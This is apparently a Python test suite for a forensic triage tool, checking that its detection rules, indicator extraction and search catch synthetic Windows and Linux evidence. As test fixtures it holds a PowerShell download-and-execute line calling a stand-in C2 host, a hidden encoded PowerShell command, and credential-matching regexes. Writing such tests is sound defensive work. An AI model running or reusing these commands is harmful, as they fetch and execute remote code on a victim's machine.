"""Search, indicator and triage-rule false negatives on rows the collectors really write (synthetic data only)."""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

from rapidtriage.artifacts.generic import GenericDocumentArtifactProvider
from rapidtriage.artifacts.linux import LinuxSystemArtifactsProvider
from rapidtriage.artifacts.windows.eventlog import WindowsEventLogProvider
from rapidtriage.artifacts.windows.execution import WindowsExecutionProvider
from rapidtriage.artifacts.windows.registry import WindowsRegistryProvider
from rapidtriage.artifacts.windows.system import WindowsSystemArtifactsProvider
from rapidtriage.core.artifact_domains import artifact_type_domain
from rapidtriage.core.case_db import CaseDatabase
from rapidtriage.core.confidence import (
    build_confidence_dashboard,
    build_reproducibility_kit,
)
from rapidtriage.core.indicators import build_indicator_summary, load_ti_feeds
from rapidtriage.core.question_packs import (
    QuestionPackError,
    load_question_packs,
    question_packs_from_payload,
    read_question_pack_file,
)
from rapidtriage.core.run import run_triage_mode
from rapidtriage.core.search import match_keywords, run_unified_search
from rapidtriage.core.search_index.regex_guard import (
    GuardedRegex,
    RegexRejected,
    analyze_regex,
)
from tests.test_parser_quality_registry import (
    REG_DWORD,
    REG_SZ,
    HiveWriter,
    Key,
    build_system_hive,
    dword,
    sz,
    write_hive,
)
from tests.triage_cases import run_case

EVENT_NS = "http://schemas.microsoft.com/win/2004/08/events/event"
DEFENDER_LOG = "Microsoft-Windows-Windows Defender/Operational"
SETUPAPI_LOG = (
    ">>>  [Device Install (Hardware initiated) - USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra&Rev_1.00\\4C530001AABBCCDD&0]\n"
    ">>>  Section start 2025/05/29 01:00:00.123\n"
    "<<<  Section end 2025/05/29 01:00:01.000\n"
    "<<<  [Exit status: SUCCESS]\n"
)


def event_xml(record_id: int, event_id: int, channel: str, provider: str, data: str) -> str:
    return (
        f'<Event xmlns="{EVENT_NS}"><System><Provider Name="{provider}"/><EventID>{event_id}</EventID>'
        f"<EventRecordID>{record_id}</EventRecordID><Channel>{channel}</Channel><Computer>PC</Computer>"
        f'<TimeCreated SystemTime="2025-05-29T01:00:{record_id:02d}Z"/></System><EventData>{data}</EventData></Event>'
    )


class TriageRulesOnCollectorRowsTests(unittest.TestCase):
    def setUp(self) -> None:
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)

    def hits(self, records, kind: str, rule_id: str, *, extra=(), incident=None) -> list:
        """Collector records the engine flags with ``rule_id`` when they are stored as ``kind``."""
        rows = [{"kind": kind, "row": record.to_dict()} for record in records]
        flagged, _expected, summary = run_case({"rows": [*rows, *extra], "incident": incident}, rule_id)
        self.assertEqual(summary["rule_errors"], {})
        return [record for index, record in enumerate(records) if (kind, index) in flagged]

    def events(self, *events: str) -> list:
        (self.root / "events.xml").write_text(f"<Events>{''.join(events)}</Events>", encoding="utf-8")
        return list(WindowsEventLogProvider().collect(self.root))

    def failed_logons(self, count: int) -> list:
        data = '<Data Name="TargetUserName">bob</Data><Data Name="IpAddress">8.8.8.8</Data><Data Name="LogonType">3</Data>'
        return self.events(*(event_xml(index, 4625, "Security", "Microsoft-Windows-Security-Auditing", data) for index in range(1, count + 1)))

    def test_builtin_detections_do_not_double_a_failed_logon_burst(self) -> None:
        records = self.failed_logons(5)
        self.assertEqual(sum(record.artifact_type == "eventlog-detection" for record in records), 5)
        self.assertEqual(self.hits(records, "eventlog", "eventlog.failed_logon_burst"), [])
        burst = self.hits(self.failed_logons(10), "eventlog", "eventlog.failed_logon_burst")
        self.assertEqual([record.artifact_type for record in burst], ["eventlog-event"] * 10)

    def test_defender_exclusion_uses_the_providers_own_field_names(self) -> None:
        exclusion = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp = 0x0"
        records = self.events(
            event_xml(1, 5007, DEFENDER_LOG, "Microsoft-Windows-Windows Defender",
                      f'<Data Name="Product Name">Defender</Data><Data Name="Old Value"></Data><Data Name="New Value">{exclusion}</Data>'),
            event_xml(2, 5007, DEFENDER_LOG, "Microsoft-Windows-Windows Defender",
                      f'<Data Name="Old Value">{exclusion}</Data><Data Name="New Value"></Data>'),
        )
        flagged = [record for record in self.hits(records, "eventlog", "eventlog.defender_exclusion_added") if record.artifact_type == "eventlog-event"]
        self.assertEqual([record.details["record_id"] for record in flagged], ["1"])

    def test_defender_exclusion_registry_keys_need_a_value(self) -> None:
        key = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths"
        rows = [
            {"kind": "windows-registry", "row": {"artifact_type": kind, "details": {field: key, "value_names": names}}}
            for kind, field in (("registry-key", "key"), ("registry-key-tree-node", "key_path"))
            for names in ([], [r"C:\Temp"])
        ]
        flagged, expected, summary = run_case({"rows": rows, "flagged": [1, 3]}, "eventlog.defender_exclusion_added")
        self.assertEqual((flagged, summary["rule_errors"]), (expected, {}))

    def test_classic_powershell_engine_event_command_line_is_checked(self) -> None:
        detail = "\tHostName=ConsoleHost\n\tHostApplication=powershell.exe -NonInteractive -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi\n\tEngineVersion=5.1"
        benign = "\tHostName=ConsoleHost\n\tHostApplication=powershell.exe -File C:\\Scripts\\backup.ps1\n\tEngineVersion=5.1"
        records = self.events(
            *(event_xml(index, 400, "Windows PowerShell", "PowerShell", f"<Data>Available</Data><Data>None</Data><Data>{text}</Data>")
              for index, text in enumerate((detail, benign), start=1))
        )
        flagged = self.hits(records, "eventlog", "eventlog.suspicious_powershell")
        self.assertEqual([record.details["record_id"] for record in flagged], ["1"])

    def test_execution_rules_read_native_hive_rows(self) -> None:
        amcache = Key("ROOT")
        item = amcache.path(r"Root\InventoryApplicationFile\Item")
        item.value("LowerCaseLongPath", REG_SZ, sz(r"c:\users\public\svchost.exe"))
        write_hive(self.root, "Windows/appcompat/Programs/Amcache.hve", HiveWriter().build(amcache))
        write_hive(self.root, "Windows/System32/config/SYSTEM", build_system_hive())
        records = list(WindowsExecutionProvider().collect(self.root))
        for rule_id in ("execution.suspicious_path", "execution.name_mismatch"):
            with self.subTest(rule_id):
                flagged = self.hits(records, "windows-execution", rule_id)
                self.assertEqual([record.artifact_type for record in flagged], ["amcache-schema-row"])
        cross = self.hits(records, "windows-execution", "execution.cross_mismatch")
        self.assertEqual([record.details["executable_path"] for record in cross], ["C:\\Tools\\a.exe"])
        self.assertEqual({record.artifact_type for record in cross}, {"shimcache-schema-entry"})
        listing = [{"files": "candidates", "row": {"path": r"C:\Windows\System32\notepad.exe", "name": "notepad.exe"}}]
        deleted = self.hits(records, "windows-execution", "execution.deleted_executable", extra=listing)
        self.assertEqual({record.artifact_type for record in deleted}, {"bam-schema-entry"})

    def test_amcache_key_time_is_not_reported_as_a_run_time(self) -> None:
        from rapidtriage.core.triage_rules.base import FlagContext, RowView
        from rapidtriage.core.triage_rules.execution import SuspiciousPath

        for artifact_type, run in (("amcache-schema-row", False), ("shimcache-schema-entry", False), ("bam-schema-entry", True)):
            row = {"artifact_type": artifact_type, "details": {"executable_path": r"C:\Users\u\Downloads\x.exe", "timestamp": "2025-05-29T01:00:00+00:00"}}
            view = RowView(kind="windows-execution", collection="artifacts", source_kind="windows-execution", index=0, row=row)
            result = SuspiciousPath().apply(view, FlagContext())
            self.assertIsNotNone(result, artifact_type)
            self.assertEqual("last_run_at" in result.evidence, run, artifact_type)

    def test_systemd_service_running_a_world_writable_script_is_flagged(self) -> None:
        units = self.root / "etc" / "systemd" / "system"
        units.mkdir(parents=True)
        (self.root / "root").mkdir()
        (units / "upd.service").write_text("[Service]\nExecStart=/tmp/x.sh\n[Install]\nWantedBy=multi-user.target\n", encoding="utf-8")
        (units / "ok.service").write_text("[Service]\nExecStart=/usr/sbin/sshd -D\n", encoding="utf-8")
        records = list(LinuxSystemArtifactsProvider().collect(self.root))
        flagged = self.hits(records, "linux-system", "antiforensics.linux_autorun_runs_something_changeable")
        self.assertEqual([record.details["unit_name"] for record in flagged], ["upd.service"])

    def test_remote_desktop_switch_is_read_from_the_hive_and_from_a_reg_export(self) -> None:
        for value in (0, 1):
            with self.subTest(value):
                system = Key("ROOT")
                system.path("Select").value("Current", REG_DWORD, dword(1))
                system.path(r"ControlSet001\Control\Terminal Server").value("fDenyTSConnections", REG_DWORD, dword(value))
                write_hive(self.root, "Windows/System32/config/SYSTEM", HiveWriter().build(system))
                (self.root / "ts.reg").write_text(
                    "Windows Registry Editor Version 5.00\n\n[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server]\n"
                    f'"fDenyTSConnections"=dword:0000000{value}\n"Other"=dword:00000000\n',
                    encoding="utf-8",
                )
                records = list(WindowsRegistryProvider().collect(self.root))
                flagged = self.hits(records, "windows-registry", "rdp.enabled")
                self.assertEqual({record.details["source_format"] for record in flagged}, set() if value else {"registry-hive", "reg"})

    def test_document_and_archive_rules_fire_on_collected_files(self) -> None:
        def zipped(entries: dict[str, bytes]) -> bytes:
            out = io.BytesIO()
            with zipfile.ZipFile(out, "w") as archive:
                for name, data in entries.items():
                    archive.writestr(name, data)
            return out.getvalue()

        def pdf(sections: int, *, linearized: bool = False) -> bytes:
            data = b"%PDF-1.4\n" + (b"1 0 obj\n<</Linearized 1>>\nendobj\n" if linearized else b"")
            previous = b""
            for _ in range(sections):
                offset = len(data)
                data += b"xref\n0 1\n0000000000 65535 f \ntrailer\n<</Size 1" + previous + b">>\nstartxref\n%d\n%%%%EOF\n" % offset
                previous = b"/Prev %d" % offset
            return data

        core = (
            b'<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            b'xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>Kim</dc:creator></cp:coreProperties>'
        )
        inner = zipped({"a.txt": b"x"})
        files = {
            "signed.pdf": pdf(2),
            "plain.pdf": pdf(1),
            "web.pdf": pdf(2, linearized=True),
            "draft.docx": zipped({"[Content_Types].xml": b"<Types/>", "docProps/core.xml": core,
                                  "word/document.xml": b'<w:document><w:ins w:id="1" w:author="Lee &amp; Park"/></w:document>'}),
            "own.docx": zipped({"[Content_Types].xml": b"<Types/>", "docProps/core.xml": core,
                                "word/document.xml": b'<w:document><w:ins w:id="1" w:author="Kim"/></w:document>'}),
            "deep.zip": zipped({"b.zip": zipped({"c.zip": inner})}),
            "flat.zip": zipped({"b.zip": inner, "c.zip": inner}),
        }
        for name, data in files.items():
            (self.root / name).write_bytes(data)
        records = list(GenericDocumentArtifactProvider().collect(self.root))
        for rule_id, expected in (
            ("documents.pdf_incremental_update", {"signed.pdf"}),
            ("documents.tracked_authors_many", {"draft.docx"}),
            ("archives.nested_deep", {"deep.zip"}),
        ):
            with self.subTest(rule_id):
                self.assertEqual({Path(record.path).name for record in self.hits(records, "generic-documents", rule_id)}, expected)
        draft = next(record for record in records if Path(record.path).name == "draft.docx")
        self.assertEqual(draft.details["tracked_change_authors"], ["Lee & Park"])

    def setupapi(self) -> list:
        (self.root / "Windows" / "INF").mkdir(parents=True, exist_ok=True)
        (self.root / "Windows" / "INF" / "setupapi.dev.log").write_text(SETUPAPI_LOG, encoding="utf-8")
        return [record for record in WindowsSystemArtifactsProvider().collect(self.root) if record.artifact_type.startswith("usb-")]

    def test_setupapi_device_rows_feed_the_usb_rules(self) -> None:
        records = self.setupapi()
        self.assertEqual(self.hits(records, "windows-system", "usb.serial_missing"), [])
        # WHY: 01:00 local in the log is 16:00Z the day before at UTC+9.
        inside = self.hits(records, "windows-system", "usb.new_device", incident=("2025-05-28T15:00:00Z", "2025-05-28T17:00:00Z"))
        self.assertEqual([record.artifact_type for record in inside], ["usb-setupapi-device"])
        outside = self.hits(records, "windows-system", "usb.new_device", incident=("2025-06-02T00:00:00Z", "2025-06-03T00:00:00Z"))
        self.assertEqual(outside, [])

    def test_setupapi_local_time_is_cited_without_an_offset(self) -> None:
        from rapidtriage.core.triage_rules.base import FlagContext, RowView, parse_time
        from rapidtriage.core.triage_rules.usb import NewDevice

        record = next(record for record in self.setupapi() if record.artifact_type == "usb-setupapi-device")
        view = RowView(kind="windows-system", collection="artifacts", source_kind="windows-system", index=0, row=record.to_dict())
        ctx = FlagContext(incident_start=parse_time("2025-05-28T15:00:00Z"), incident_end=parse_time("2025-05-28T17:00:00Z"))
        result = NewDevice().apply(view, ctx)
        self.assertIsNotNone(result)
        self.assertEqual(result.evidence["first_install_at"], "2025-05-29T01:00:00.123")
        self.assertIn("시간대 미확정", result.note)


class SearchAndIndicatorTextTests(unittest.TestCase):
    def setUp(self) -> None:
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)

    def write(self, name: str, payload: object) -> str:
        path = self.root / name
        path.write_text(json.dumps(payload, ensure_ascii=False), encoding="utf-8")
        return str(path)

    def test_scan_search_matches_backslashes_and_quotes_as_written(self) -> None:
        details = {"user_name": "CORP\\kim", "command_line": 'cmd.exe /c "del C:\\temp\\new.txt"', "note": "first line\nsecond line"}
        outputs = {
            "files": self.write("files.json", {"candidates": [{"path": "C:\\Users\\홍길동\\Desktop\\계약서.hwp", "name": "계약서.hwp", "categories": []}]}),
            "artifacts_eventlog": self.write(
                "eventlog.json", {"artifacts": [{"artifact_type": "eventlog-event", "path": "Security.evtx", "details": details}]}
            ),
        }
        cases = [
            ("C:\\Users\\홍길동", "exact", "files"),
            ("홍길동\\desktop\\계약서", "exact", "files"),
            ("corp\\kim", "exact", "artifacts"),
            ('/c "del', "exact", "artifacts"),
            ("c:\\temp\\new.txt", "exact", "artifacts"),
            (r"CORP\\kim", "regex", "artifacts"),
        ]
        for keyword, mode, source in cases:
            with self.subTest(keyword):
                result = run_unified_search({"outputs": outputs}, [keyword], search_mode=mode, include_ocr=False, include_analysis=False)
                self.assertEqual([match["source"] for match in result["matches"]], [source])

    def test_url_in_a_script_block_longer_than_4096_characters_is_extracted(self) -> None:
        script = "Write-Output 'x'\n" * 400 + "IEX (New-Object Net.WebClient).DownloadString('https://c2.example.org/a.ps1')"
        row = {"artifact_type": "eventlog-event", "path": "ps.evtx", "details": {"script_block_text": script}}
        summary = build_indicator_summary({"outputs": {"artifacts_eventlog": self.write("eventlog.json", {"artifacts": [row]})}})
        self.assertIn("https://c2.example.org/a.ps1", {item["value"] for item in summary["indicators"]})

    def test_url_kept_only_in_a_list_is_extracted_the_same_way_when_streamed(self) -> None:
        details = {"url_candidates": ["https://c2.example.org/a", None, ["https://nested.example.org/b"]], "row_hashes": ["https://tool.example.org/x"]}
        row = {"artifact_type": "sticky-note", "path": "plum.sqlite", "details": details}
        ioc = {"rule_id": "r", "type": "ip", "value": "203.0.113.9"}
        outputs = {"artifacts_generic-documents": self.write("g.json", {"artifacts": [{**row, "ioc_hits": [ioc]}]})}
        results = [
            build_indicator_summary({"outputs": outputs}, streamed_outputs=streamed)["indicators"]
            for streamed in ((), ("artifacts_generic-documents",))
        ]
        urls = [{(item["value"], item["count"]) for item in indicators} for indicators in results]
        self.assertEqual(urls[0], urls[1])
        self.assertEqual(
            {value for value, _count in urls[0]},
            {"https://c2.example.org/a", "https://nested.example.org/b", "c2.example.org", "nested.example.org"},
        )
        source = next(item for item in results[0] if item["value"] == "https://c2.example.org/a")["sources"][0]
        self.assertEqual(source["pointer"], "/artifacts/0/details/url_candidates/0")

    def test_timestamp_outside_the_utc_year_range_does_not_stop_search_or_rules(self) -> None:
        from rapidtriage.core.rules import parse_timestamp
        from rapidtriage.core.timeline import TimelineStats, normalize_event_time

        edges = ("0001-01-01T00:00:00+14:00", "9999-12-31T23:59:59-14:00")
        rows = [{"artifact_type": "eventlog-event", "path": "a.evtx", "details": {"timestamp": edge, "user_name": "kim"}} for edge in edges]
        outputs = {"artifacts_eventlog": self.write("eventlog.json", {"artifacts": rows})}
        result = run_unified_search({"outputs": outputs}, ["kim"], include_ocr=False)
        self.assertEqual(len(result["matches"]), 2)
        self.assertEqual([parse_timestamp(edge) for edge in edges], [None, None])
        stats = TimelineStats()
        self.assertIsNone(normalize_event_time("0001-01-01T00:00:00", stats=stats, event_type="e", field_path="f", timezone="+09:00"))
        self.assertEqual(stats.unparseable["f"], 1)
        future = [
            {"kind": "email", "row": {"artifact_type": "email-message", "details": {"timestamp": edge, "date": edge, "from": "a@corp.example"}}}
            for edge in (*edges, "9999-12-31T23:59:59Z")
        ]
        flagged, expected, summary = run_case({"rows": future, "flagged": [0, 1, 2]}, "generic.timestamp_out_of_range")
        self.assertEqual((flagged, summary["rule_errors"]), (expected, {}))

    def test_ti_feeds_saved_with_a_byte_order_mark_keep_every_indicator(self) -> None:
        for name, text in (
            ("feed.csv", "value,type,severity\nevil.example,domain,high\n"),
            ("feed.txt", "evil.example\n"),
            ("feed.json", '[{"value": "evil.example", "type": "domain"}]'),
        ):
            with self.subTest(name):
                path = self.root / name
                path.write_text(text, encoding="utf-8-sig")
                feeds, sources = load_ti_feeds([path])
                self.assertEqual(list(feeds), [("domain", "evil.example")])
                self.assertEqual(sources[0]["indicator_count"], 1)


class RegexGuardTests(unittest.TestCase):
    def test_small_repeats_that_multiply_are_rejected(self) -> None:
        for pattern in (
            "(?:a{1,20}){1,30}X", "a?" * 28 + "X", "(?:ab?|a){1,30}X", "(?:aa?)+X", "a{0,32}" * 5 + "X",
            r"(?i:(?:a{1,20}A){1,30})X",
        ):
            with self.subTest(pattern=pattern), self.assertRaises(RegexRejected):
                analyze_regex(pattern)
        for pattern in (
            r"\b(?:\d{1,3}\.){3}\d{1,3}\b",
            r"\b(?:\d[ -]*?){13,16}\b",
            r"(?:[0-9a-f]{1,4}:){7}[0-9a-f]{1,4}",
            r"[\w.+-]+@[\w-]+(?:\.[\w-]{1,30}){1,5}",
            r"(?:[A-Z][a-z]{1,10} ){1,6}",
            r"\d{6}[- ]?[1-4]\d{6}",
            r"https?://(?:www\.)?[^/ ]+/\S*\.(?:exe|dll|ps1|php)",
            r"(?:password|passwd|pwd|pass)\s*[:=]\s*\S+",
            r".*a.*b[0-9]{1,3}\b",
        ):
            with self.subTest(pattern=pattern):
                analyze_regex(pattern, ignorecase=True)

    def test_a_long_match_across_a_window_edge_is_found(self) -> None:
        for pattern, body in (
            (r"token=[0-9a-f]{160}", "token=" + "a" * 160),
            (r"\b[0-9a-f]{128}\b", "a" * 128),
            (r"-----BEGIN[^-]+-----[^-]+-----END", "-----BEGIN KEY-----" + "Q" * 600 + "-----END"),
        ):
            matcher = GuardedRegex(analyze_regex(pattern).compiled)
            missed = [
                offset for offset in range(0, 2400, 7)
                if matcher.search("z" * offset + " " + body + " " + "z" * 2600) != (offset + 1, offset + 1 + len(body))
            ]
            self.assertEqual(missed, [], pattern)

    def test_a_long_line_without_the_required_text_is_not_scanned_from_every_character(self) -> None:
        code = (
            "from rapidtriage.core.search import match_keywords\n"
            "print(match_keywords('ab' * 400_000, ['.*passwd', r'[\\w.+-]+@corp'], search_options={'search_mode': 'regex'}))"
        )
        done = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=60, check=True)
        self.assertEqual(done.stdout.strip(), "[]")
        options = {"search_mode": "regex"}
        self.assertEqual(match_keywords("x KIM@CORP", [r"[\w.+-]+@corp"], search_options=options), [r"[\w.+-]+@corp"])


class QuestionPackFileTests(unittest.TestCase):
    def test_bom_wrong_encoding_and_missing_file(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "words.json"
            path.write_text(json.dumps({"유출 단어": ["대외비"]}, ensure_ascii=False), encoding="utf-8-sig")
            self.assertEqual(read_question_pack_file(path)[0]["keywords"], ["대외비"])
            path.write_bytes('{"유출": ["대외비"]}'.encode("cp949"))
            with self.assertRaises(QuestionPackError):
                read_question_pack_file(path)
            with (
                mock.patch.dict(os.environ, {"RAPIDTRIAGE_QUESTION_PACKS": str(Path(tmp) / "typo.json")}),
                self.assertRaises(QuestionPackError),
            ):
                load_question_packs()

    def test_names_that_differ_only_in_punctuation_keep_their_own_words(self) -> None:
        rows = question_packs_from_payload({"도구 C++": ["a"], "도구 C#": ["b"], "도구 C 2": ["c"]}, origin="기관")
        self.assertEqual(len({row["id"] for row in rows}), 3)


class CaseIndexRecallTests(unittest.TestCase):
    """One small run with a case DB: two rows of one type share every value, names hold the keyword inside a word."""

    @classmethod
    def setUpClass(cls) -> None:
        temp = tempfile.TemporaryDirectory()
        cls.addClassCleanup(temp.cleanup)
        base = Path(temp.name)
        root = base / "evidence"
        documents = root / "Users" / "kim" / "Documents"
        documents.mkdir(parents=True)
        for name in ("송금 내역.txt", "홍길동송금확인.txt", "MyPassword List.txt", "password.txt"):
            (documents / name).write_text("본문 없음", encoding="utf-8")
        config = root / "Windows" / "System32" / "config"
        config.mkdir(parents=True)
        servers = "".join(
            f'[HKEY_CURRENT_USER\\Software\\Microsoft\\Terminal Server Client\\Servers\\10.0.0.{host}]\n"UsernameHint"="CORP\\\\alice"\n\n'
            for host in (50, 51)
        )
        (config / "rdp.reg").write_text(f"Windows Registry Editor Version 5.00\n\n{servers}", encoding="utf-8")
        cls.summary = run_triage_mode(root, mode="fraud", output_dir=base / "out")
        cls.out = base / "out"
        cls.database = CaseDatabase(cls.out / "rapidtriage-case.db")
        cls.case_id = cls.summary["case_db"]["case_id"]

    def names(self, keyword: str) -> dict[str, list[str]]:
        found = self.database.search_case(case_id=self.case_id, keywords=[keyword], sources=["files"])
        return {Path(match["path"]).name: match["matched_keywords"] for match in found["matches"]}

    def test_case_search_finds_a_keyword_inside_a_file_name_word(self) -> None:
        self.assertEqual(self.names("송금"), {"송금 내역.txt": ["송금"], "홍길동송금확인.txt": ["송금"]})
        self.assertEqual(set(self.names("password")), {"password.txt", "MyPassword List.txt"})
        self.assertEqual(set(self.names("password list")), {"MyPassword List.txt"})
        self.assertEqual(self.names("송금내역"), {})

    def test_value_shared_by_every_row_of_a_type_is_searchable(self) -> None:
        scan = run_unified_search(self.summary, ["alice"], sources=["artifacts"], include_ocr=False, include_analysis=False, use_case_db=False)
        indexed = run_unified_search(self.summary, ["alice"], sources=["artifacts"], include_ocr=False, include_analysis=False)
        self.assertEqual((scan["backend"], indexed["backend"]), ("scan", "fts"))
        keys = [{(match["kind"], match["pointer"]) for match in payload["matches"]} for payload in (scan, indexed)]
        self.assertGreaterEqual(len(keys[0]), 2)
        self.assertEqual(keys[0], keys[1])
        self.assertFalse(any("type_constants" in match["metadata"] for match in indexed["matches"]))
        case_hits = self.database.search_case(case_id=self.case_id, keywords=["alice"], sources=["artifacts"])
        self.assertGreaterEqual(len(case_hits["matches"]), 2)


class RunRecordCountTests(unittest.TestCase):
    def setUp(self) -> None:
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)

    def run_dir(self, name: str, user: str, *, rows: int = 5) -> Path:
        """A run whose artifact output keeps two preview rows inline and every row in JSONL."""
        folder = self.root / name
        folder.mkdir()
        records = [
            {"artifact_type": "eventlog-event", "path": "Security.evtx", "details": {"parser": "evtx", "user_name": user if index == rows - 1 else "kim"}}
            for index in range(rows)
        ]
        (folder / "eventlog.jsonl").write_text("".join(json.dumps(row) + "\n" for row in records), encoding="utf-8")
        output = folder / "eventlog.json"
        output.write_text(
            json.dumps({"command": "artifacts", "kind": "eventlog", "artifacts": records[:2], "record_count": rows,
                        "records_path": str(folder / "eventlog.jsonl"), "records_file": "eventlog.jsonl"}),
            encoding="utf-8",
        )
        summary = folder / "rapidtriage-run-summary.json"
        summary.write_text(json.dumps({"command": "run", "outputs": {"artifacts_eventlog": str(output)}}), encoding="utf-8")
        return folder

    def test_dashboard_counts_every_streamed_row_and_names_unreadable_outputs(self) -> None:
        folder = self.run_dir("a", "lee")
        self.assertEqual(build_confidence_dashboard(folder)["summary"]["record_count"], 5)
        (folder / "eventlog.jsonl").unlink()
        broken = build_confidence_dashboard(folder)
        self.assertEqual(broken["summary"]["unreadable_outputs"], ["artifacts_eventlog"])
        self.assertEqual(broken["status"], "validation-required")

    def test_reproducibility_compares_streamed_rows(self) -> None:
        first, same, other = self.run_dir("a", "lee"), self.run_dir("b", "lee"), self.run_dir("c", "park")
        self.assertEqual(build_reproducibility_kit(baseline_run=first, candidate_run=same, output_dir=self.root / "k1")["status"], "reproducible")
        changed = build_reproducibility_kit(baseline_run=first, candidate_run=other, output_dir=self.root / "k2")
        self.assertEqual(changed["status"], "differences-detected")
        self.assertEqual(changed["comparisons"][0]["candidate_record_count"], 5)

    def test_setupapi_device_rows_belong_to_connected_devices(self) -> None:
        self.assertEqual(artifact_type_domain("windows-system", "usb-setupapi-device"), "devices")


if __name__ == "__main__":
    unittest.main()
